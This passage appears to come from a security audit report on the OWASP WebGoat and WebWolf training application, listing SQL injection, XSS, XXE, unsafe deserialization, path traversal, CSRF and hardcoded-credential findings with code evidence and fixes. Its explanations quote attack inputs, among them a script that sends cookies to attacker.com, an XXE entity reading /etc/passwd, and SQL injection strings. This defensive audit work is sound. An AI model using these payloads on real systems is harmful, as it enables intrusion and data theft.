- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
      String query =
          "SELECT * FROM employees WHERE last_name = '"
              + name
              + "' AND auth_tan = '"
              + auth_tan
              + "'";
```
- **Explanation**: The `name` and `auth_tan` parameters, sourced directly from user-controlled `@RequestParam` inputs, are concatenated into the SQL query string without any sanitization or use of parameterized queries. An attacker can inject arbitrary SQL through either parameter (e.g., `' OR '1'='1' --`), allowing them to bypass authentication, extract all employee records, or execute arbitrary database commands.

---

### [HIGH] Reflected Cross-Site Scripting (XSS) via Exception Message

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:89`
- **CWE**: CWE-79
- **Evidence**:
```java
      } catch (SQLException e) {
        return failed(this)
            .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
            .build();
      }
```
- **Explanation**: The `SQLException` message is embedded directly into an HTML response without any output encoding. An attacker can craft input that causes a database error whose message reflects attacker-controlled content (e.g., via error-based SQL injection techniques), injecting arbitrary JavaScript. The same pattern repeats at line 95 for the generic `Exception` catch block.

---

### [HIGH] Reflected Cross-Site Scripting (XSS) via Unescaped Database Content

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:118`
- **CWE**: CWE-79
- **Evidence**:
```java
          table.append("<td>" + results.getString(i) + "</td>");
```
- **Explanation**: Database column values are inserted directly into HTML table cells without any output encoding. If an attacker can store malicious payloads in the database (e.g., via a prior SQL injection or through another application feature), those payloads will execute as JavaScript in the browser of any user viewing the results. The same issue exists for column names at line 110.

---

### [MEDIUM] SQL Injection in Access Log Function

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:137`
- **CWE**: CWE-89
- **Evidence**:
```java
      String logQuery =
          "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";
```
- **Explanation**: The `action` parameter (which originates from the user-controlled SQL query string) is concatenated into an `INSERT` statement. Although single quotes are replaced with double quotes at line 132, this mitigation is insufficient. An attacker can use backslash-based escape techniques (e.g., `\` as the last character in the `name` parameter) to break out of the string context in MySQL and inject arbitrary SQL into the `access_log` table, potentially performing data exfiltration or destructive operations.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [CRITICAL] SQL Injection via String Concatenation

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java`:50
- **CWE**: CWE-89
- **Evidence**:
```java
    String queryInjection =
        "SELECT * FROM employees WHERE last_name = '"
            + name
            + "' AND auth_tan = '"
            + auth_tan
            + "'";
```
- **Explanation**: The `name` and `auth_tan` parameters are taken directly from user input (`@RequestParam`) and concatenated into a SQL query string without any sanitization or use of parameterized queries. An attacker can inject arbitrary SQL commands (e.g., `UPDATE employees SET salary = 999999 WHERE auth_tan = '3SL99A'`) to modify database records, exfiltrate data, or perform other malicious actions.

### [MEDIUM] Reflected Cross-Site Scripting (XSS) via SQL Exception Message

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java`:87
- **CWE**: CWE-79
- **Evidence**:
```java
  } catch (SQLException e) {
    return failed(this)
        .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
        .build();
  }
```
- **Explanation**: When a `SQLException` occurs, the exception message (`e.getMessage()`) is directly concatenated into an HTML response string without proper encoding. Since the SQL query is constructed from user input, an attacker can craft input that causes a specific SQL error message containing malicious JavaScript (e.g., `<script>alert(1)</script>`). This script is then reflected back to the user's browser, leading to a Reflected XSS attack.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [CRITICAL] Unsafe Deserialization via XStream

- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```java
XStream xstream = new XStream();
xstream.setClassLoader(Contact.class.getClassLoader());
xstream.alias("contact", ContactImpl.class);
xstream.ignoreUnknownElements();
Contact contact = null;

try {
  if (!StringUtils.isEmpty(payload)) {
    payload =
        payload
            .replace("+", "")
            .replace("\r", "")
            .replace("\n", "")
            .replace("> ", ">")
            .replace(" <", "<");
  }
  contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The `payload` parameter, which originates directly from user input (`@RequestParam String payload`), is deserialized using `XStream.fromXML()` without any security framework or type restrictions. An attacker can supply a crafted XML payload to instantiate arbitrary classes and invoke their methods, leading to Remote Code Execution (RCE) on the server. The minor string replacements performed on the payload do not mitigate this vulnerability.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected Cross-Site Scripting (XSS)

- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```java
cart.append("<p>We have charged credit card:" + field1 + "<br />");
```
- **Explanation**: The `field1` request parameter is directly concatenated into the HTML response string (`cart`) without any output encoding or sanitization. The `XSS_PATTERN` check on line 74 is used only to determine the lesson success/failure state, not to sanitize the output. An attacker can craft a URL with a malicious payload in the `field1` parameter (e.g., `<script>document.location='https://attacker.com/steal?cookie='+document.cookie</script>`). When a victim visits this URL, the script executes in their browser, enabling session hijacking, credential theft, or actions performed on behalf of the user.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [MEDIUM] Path Traversal via Unsanitized Username in File Path Construction

- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:56`
- **CWE**: CWE-22
- **Evidence**:
```java
File targetDirectory = new File(webGoatHomeDirectory, "/XXE/" + user.getUsername());
```
- **Explanation**: The `user.getUsername()` value is concatenated directly into a file path without any sanitization or validation. If a username contains path traversal sequences (e.g., `../../etc`), the `targetDirectory` will resolve outside the intended `webGoatHomeDirectory/XXE/` directory. An attacker who can control their username (e.g., through registration or an administrative function) could cause the application to create directories and write the `secret.txt` file to arbitrary locations on the filesystem. This could lead to overwriting sensitive files or planting files in unexpected locations.

---

### [MEDIUM] Information Disclosure via Exception Details in Response

- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:85`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
    return failed(this).output(e.toString()).build();
}
```
- **Explanation**: When XML parsing fails, the raw exception message (`e.toString()`) is returned directly to the user in the HTTP response. This can leak internal implementation details such as class names, library versions, XML parser internals, or file paths. An attacker can use this information to craft more targeted attacks (e.g., understanding the XML parser configuration for XXE exploitation, or discovering internal file structures).

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) Injection via Conditional Security Controls

- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68`
- **CWE**: CWE-611
- **Evidence**:
```java
  protected Comment parseXml(String xml, boolean securityEnabled)
      throws XMLStreamException, JAXBException {
    var jc = JAXBContext.newInstance(Comment.class);
    var xif = XMLInputFactory.newInstance();

    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));

    var unmarshaller = jc.createUnmarshaller();
    return (Comment) unmarshaller.unmarshal(xsr);
  }
```
- **Explanation**: The `parseXml` method conditionally applies XXE protection based on the `securityEnabled` boolean parameter. When `securityEnabled` is `false`, the `XMLInputFactory` is created without disabling external entity processing (`XMLConstants.ACCESS_EXTERNAL_DTD` and `XMLConstants.ACCESS_EXTERNAL_SCHEMA`). If an attacker can influence the `securityEnabled` parameter (e.g., via a request parameter or API call) or if the application defaults to `false`, they can submit malicious XML containing external entity declarations (e.g., `<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>`) to read arbitrary files from the server, perform Server-Side Request Forgery (SSRF), or cause Denial of Service. Even when `securityEnabled` is true, relying on `ACCESS_EXTERNAL_DTD` alone without disabling `IS_SUPPORTING_EXTERNAL_ENTITIES` may be insufficient depending on the underlying XML parser implementation.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [MEDIUM] Information Disclosure via Stack Trace Exposure

- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66-67`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```java
      } catch (Exception e) {
        String error = ExceptionUtils.getStackTrace(e);
        attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
      }
```
- **Explanation**: When XML parsing fails (e.g., due to a malformed XXE payload), the full Java stack trace is captured via `ExceptionUtils.getStackTrace(e)` and returned directly to the client in the HTTP response. This can leak sensitive internal information such as:
  - Internal package and class names
  - File system paths on the server
  - Library versions in use
  - Database connection details or other configuration embedded in exception messages
  
  An attacker can use this information to map the application's internals and craft more targeted attacks.

---

### [MEDIUM] XML External Entity (XXE) Processing

- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611 (Improper Restriction of XML External Entity Reference)
- **Evidence**:
```java
        Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The `parseXml` method is called with a `false` parameter (likely indicating "not secure" or "allow entities"). While this is an intentional educational exercise in WebGoat, the code demonstrates a real XXE vulnerability pattern. If `parseXml` does not properly disable external entity resolution in the underlying XML parser, an attacker could:
  - Read arbitrary files from the server (e.g., `/etc/passwd`)
  - Perform Server-Side Request Forgery (SSRF) via external entities
  - Cause Denial of Service via entity expansion (billion laughs attack)
  
  The `checkSolution` method at line 83-93 explicitly checks for file system directory names in the parsed output, confirming the exercise expects file disclosure via XXE.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [MEDIUM] Information Disclosure via Stack Trace Exposure

- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60`
- **CWE**: CWE-209
- **Evidence**:
```java
      } catch (Exception e) {
        error = ExceptionUtils.getStackTrace(e);
      }
      return failed(this).output(error).build();
```
- **Explanation**: When XML parsing or comment processing fails, the full Java stack trace is captured via `ExceptionUtils.getStackTrace(e)` and returned directly to the client in the HTTP response. An attacker can trigger exceptions (e.g., by sending malformed XML) to extract internal application details such as class names, library versions, file paths, and internal logic flow. This information significantly aids reconnaissance for further attacks, such as identifying specific vulnerable library versions or understanding internal code structure.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path Traversal in File Upload via Unsanitized Filename

- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```java
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: The `multipartFile.getOriginalFilename()` value is taken directly from the client-supplied multipart request and resolved against the destination directory without any sanitization. An attacker can supply a filename containing path-traversal sequences (e.g., `../../../../etc/cron.d/malicious` or `../../../path/to/other/user/important.txt`). Because `Path.resolve()` does not restrict the result to the base directory when the argument is an absolute path or contains `..` segments, the file can be written **outside** the intended `fileLocation/<username>` directory. This allows:
  1. **Overwriting arbitrary files** on the server (e.g., application configs, JARs, other users' files).
  2. **Writing malicious files** to sensitive locations (e.g., web-accessible directories, startup scripts).
  3. **Deleting arbitrary files** via the preceding `Files.deleteIfExists()` call.

  The fix is to normalize the resolved path and verify it remains within `destinationDir`, or to strip/validate the filename to reject `..` and `/` characters.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

### [HIGH] Path Traversal via Unrestricted File-Based Resource Handler

- **File**: `src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java:25`
- **CWE**: CWE-22
- **Evidence**:
```java
registry.addResourceHandler("/files/**").addResourceLocations("file:///" + fileLocation + "/");
```
- **Explanation**: The `/files/**` resource handler maps directly to a filesystem directory using a `file:///` URL without any path canonicalization or traversal protection. An attacker can use URL-encoded path traversal sequences (e.g., `/files/..%252f..%252f..%252fetc/passwd` or `/files/....//....//etc/passwd`) to escape the intended `fileLocation` directory and read arbitrary files from the server's filesystem. Depending on the Spring version and servlet container normalization behavior, double-encoding or mixed traversal sequences may bypass built-in protections. This exposes sensitive files such as configuration files, credentials, source code, or other application data.

Additionally, the `UserInterceptor` registered on line 43 has no path pattern restrictions, but even if it provides authentication, any authenticated user can traverse to read files outside the intended directory.

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [CRITICAL] CSRF Protection Disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF protection is explicitly disabled for the entire application. An attacker can craft a malicious page that, when visited by an authenticated user, causes the browser to issue state-changing requests (e.g., `POST /files`, `POST /requests`) on behalf of the victim without their knowledge or consent. Since the application also has form-based login and OAuth2 login, all authenticated actions are vulnerable to cross-site request forgery.

---

### [HIGH] Use of NoOpPasswordEncoder (Plaintext Password Storage)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85-86`
- **CWE**: CWE-327
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: Passwords are stored and compared in plaintext with no hashing or salting. If the database or any storage layer is compromised, all user credentials are immediately exposed. Additionally, plaintext passwords may be visible in memory dumps, logs, or during transmission if not otherwise protected. This violates fundamental credential protection practices.

---

### [MEDIUM] Unauthenticated File Upload and Request Creation Endpoints
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:44`
- **CWE**: CWE-306
- **Evidence**:
```java
auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: The `POST /files` and `POST /requests` endpoints are accessible without authentication. An unauthenticated attacker can upload arbitrary files or create requests, potentially leading to stored content abuse, resource exhaustion (disk/memory), or serving as a vector for further attacks (e.g., hosting malicious payloads). Combined with the disabled CSRF protection, this also allows cross-origin unauthenticated actions.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

### [MEDIUM] Plaintext Password Storage

- **File**: `src/main/java/org/owasp/webgoat/webwolf/user/UserService.java:31`
- **CWE**: CWE-256 (Plaintext Storage of a Password)
- **Evidence**:
```java
  public void addUser(final String username, final String password) {
    userRepository.save(new WebWolfUser(username, password));
  }
```
- **Explanation**: The `addUser` method passes the raw `password` string directly into the `WebWolfUser` constructor and persists it via the repository. There is no evidence of any password-hashing mechanism (e.g., BCrypt, Argon2) being applied before storage. If the underlying `WebWolfUser` entity does not internally hash the password (which is not standard practice and not visible here), the password is stored in plaintext in the database. An attacker who gains read access to the database (e.g., via SQL injection, backup exposure, or direct DB access) would obtain all user credentials in cleartext, enabling credential stuffing and account takeover across other services.

## src/main/resources/application-webgoat.properties

### [HIGH] Hardcoded Keystore Password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The SSL keystore password has a hardcoded default value of `password`. If the environment variable `WEBGOAT_KEYSTORE_PASSWORD` is not set, the application uses this weak, well-known password. An attacker who obtains the keystore file can easily decrypt it and extract the private key, enabling them to impersonate the server (MITM attacks) or decrypt intercepted TLS traffic.

### [MEDIUM] Hardcoded OAuth Client Credentials
- **File**: `src/main/resources/application-webgoat.properties:84-85`
- **CWE**: CWE-798
- **Evidence**:
```
spring.security.oauth2.client.registration.github.client-id=${WEBGOAT_OAUTH_CLIENTID:dummy}
spring.security.oauth2.client.registration.github.client-secret=${WEBGOAT_OAUTH_CLIENTSECRET:dummy}
```
- **Explanation**: The OAuth2 client ID and client secret for GitHub integration have hardcoded default values (`dummy`). If deployed without setting the corresponding environment variables, the OAuth flow will either fail or, worse, if these are accidentally set to real but weak values, an attacker could impersonate the application to the OAuth provider or intercept authorization codes.

### [MEDIUM] Stack Trace Information Disclosure
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: Setting `include-stacktrace=always` causes full Java stack traces to be included in HTTP error responses sent to clients. This exposes internal application structure, class names, file paths, library versions, and potentially sensitive data contained in local variables, which significantly aids attackers in reconnaissance and crafting targeted exploits.

### [MEDIUM] Sensitive Actuator Endpoints Exposed
- **File**: `src/main/resources/application-webgoat.properties:81-82`
- **CWE**: CWE-200
- **Evidence**:
```
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The Spring Boot Actuator is configured to expose the `env` and `configprops` endpoints with full details. The `env` endpoint reveals all environment properties including database connection strings, secrets, and configuration values. The `configprops` endpoint exposes all `@ConfigurationProperties` beans. Combined with `show-details=always` on health, this provides attackers with comprehensive internal application information without requiring authentication (unless separately secured at the filter level).

### [MEDIUM] Insecure HTTP Communication for Internal URLs
- **File**: `src/main/resources/application-webgoat.properties:47`
- **CWE**: CWE-319
- **Evidence**:
```
webgoat.url=http://${webgoat.host}:${server.port}${server.servlet.context-path}
```
- **Explanation**: The application URL is constructed using `http://` rather than `https://`. Even though SSL is configured (lines 12-16), the advertised URL uses plaintext HTTP. This means all communication including session cookies, credentials, and sensitive data transmitted via this URL is unencrypted and susceptible to interception via network sniffing or MITM attacks. The same issue applies to `webgoat.mail.url` (line 52) and `webwolf.url` (line 57).

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [MEDIUM] Hardcoded Credentials in Client-Side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```javascript
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password `"bm5nhSkxCXZkKRy4"` is hardcoded directly in client-side JavaScript. Any user can view the page source or intercept the request to extract these credentials, gaining unauthorized access to the application as the user "Jerry".

---

### [MEDIUM] Sensitive Tokens Stored in localStorage
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13-14`
- **CWE**: CWE-922
- **Evidence**:
```javascript
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: JWT access and refresh tokens are stored in `localStorage`, which is accessible to any JavaScript running on the page. If an attacker achieves XSS (Cross-Site Scripting) on the application, they can easily exfiltrate both tokens via `localStorage.getItem()`, leading to full session hijacking. Storing tokens in `httpOnly` cookies would mitigate this risk.

---

### [LOW] Refresh Token Sent in Request Body While Access Token in Header (Inconsistent Token Handling)
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:30-35`
- **CWE**: CWE-522
- **Evidence**:
```javascript
headers: {
    'Authorization': 'Bearer ' + localStorage.getItem('access_token')
},
type: 'POST',
url: 'JWT/refresh/newToken',
data: JSON.stringify({refresh_token: localStorage.getItem('refresh_token')})
```
- **Explanation**: The refresh token is sent in the JSON request body rather than in a secure header or cookie. While the dev comment on line 19 mentions avoiding tokens in access logs, the refresh token in the request body could still be logged by intermediate proxies, WAFs, or application-level request logging. Additionally, the access token is sent as a Bearer header while the refresh token is in the body—an inconsistent approach that may indicate incomplete security hardening.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] DOM-Based Cross-Site Scripting (XSS) via Unsanitized HTML Rendering

- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:173`
- **CWE**: CWE-79
- **Evidence**:
```javascript
              renderFeedback: function (feedback) {
                  var s = this.removeSlashesFromJSON(feedback);
                  this.$curFeedback.html(polyglot.t(s) || "");
                  this.$curFeedback.show(400)

              },
```
- **Explanation**: The `renderFeedback` function takes the `feedback` string from the server response, processes it, and inserts it directly into the DOM using jQuery's `.html()` method. If the server response (or an attacker performing a Man-in-the-Middle attack) contains malicious JavaScript (e.g., `<img src=x onerror=alert(1)>`), it will be executed in the context of the victim's browser. The same vulnerability exists in `renderOutput` at line 180.

### [MEDIUM] DOM-Based Cross-Site Scripting (XSS) in Test Parameter Display

- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:216`
- **CWE**: CWE-79
- **Evidence**:
```javascript
              /* for testing */
              showTestParam: function (param) {
                  this.$el.find('.lesson-content').html('test:' + param);
              },
```
- **Explanation**: The `showTestParam` function concatenates the `param` argument directly into an HTML string and renders it using `.html()`. If `param` is derived from user-controllable input (e.g., URL parameters or other untrusted sources), an attacker can inject arbitrary HTML/JavaScript which will be executed immediately.
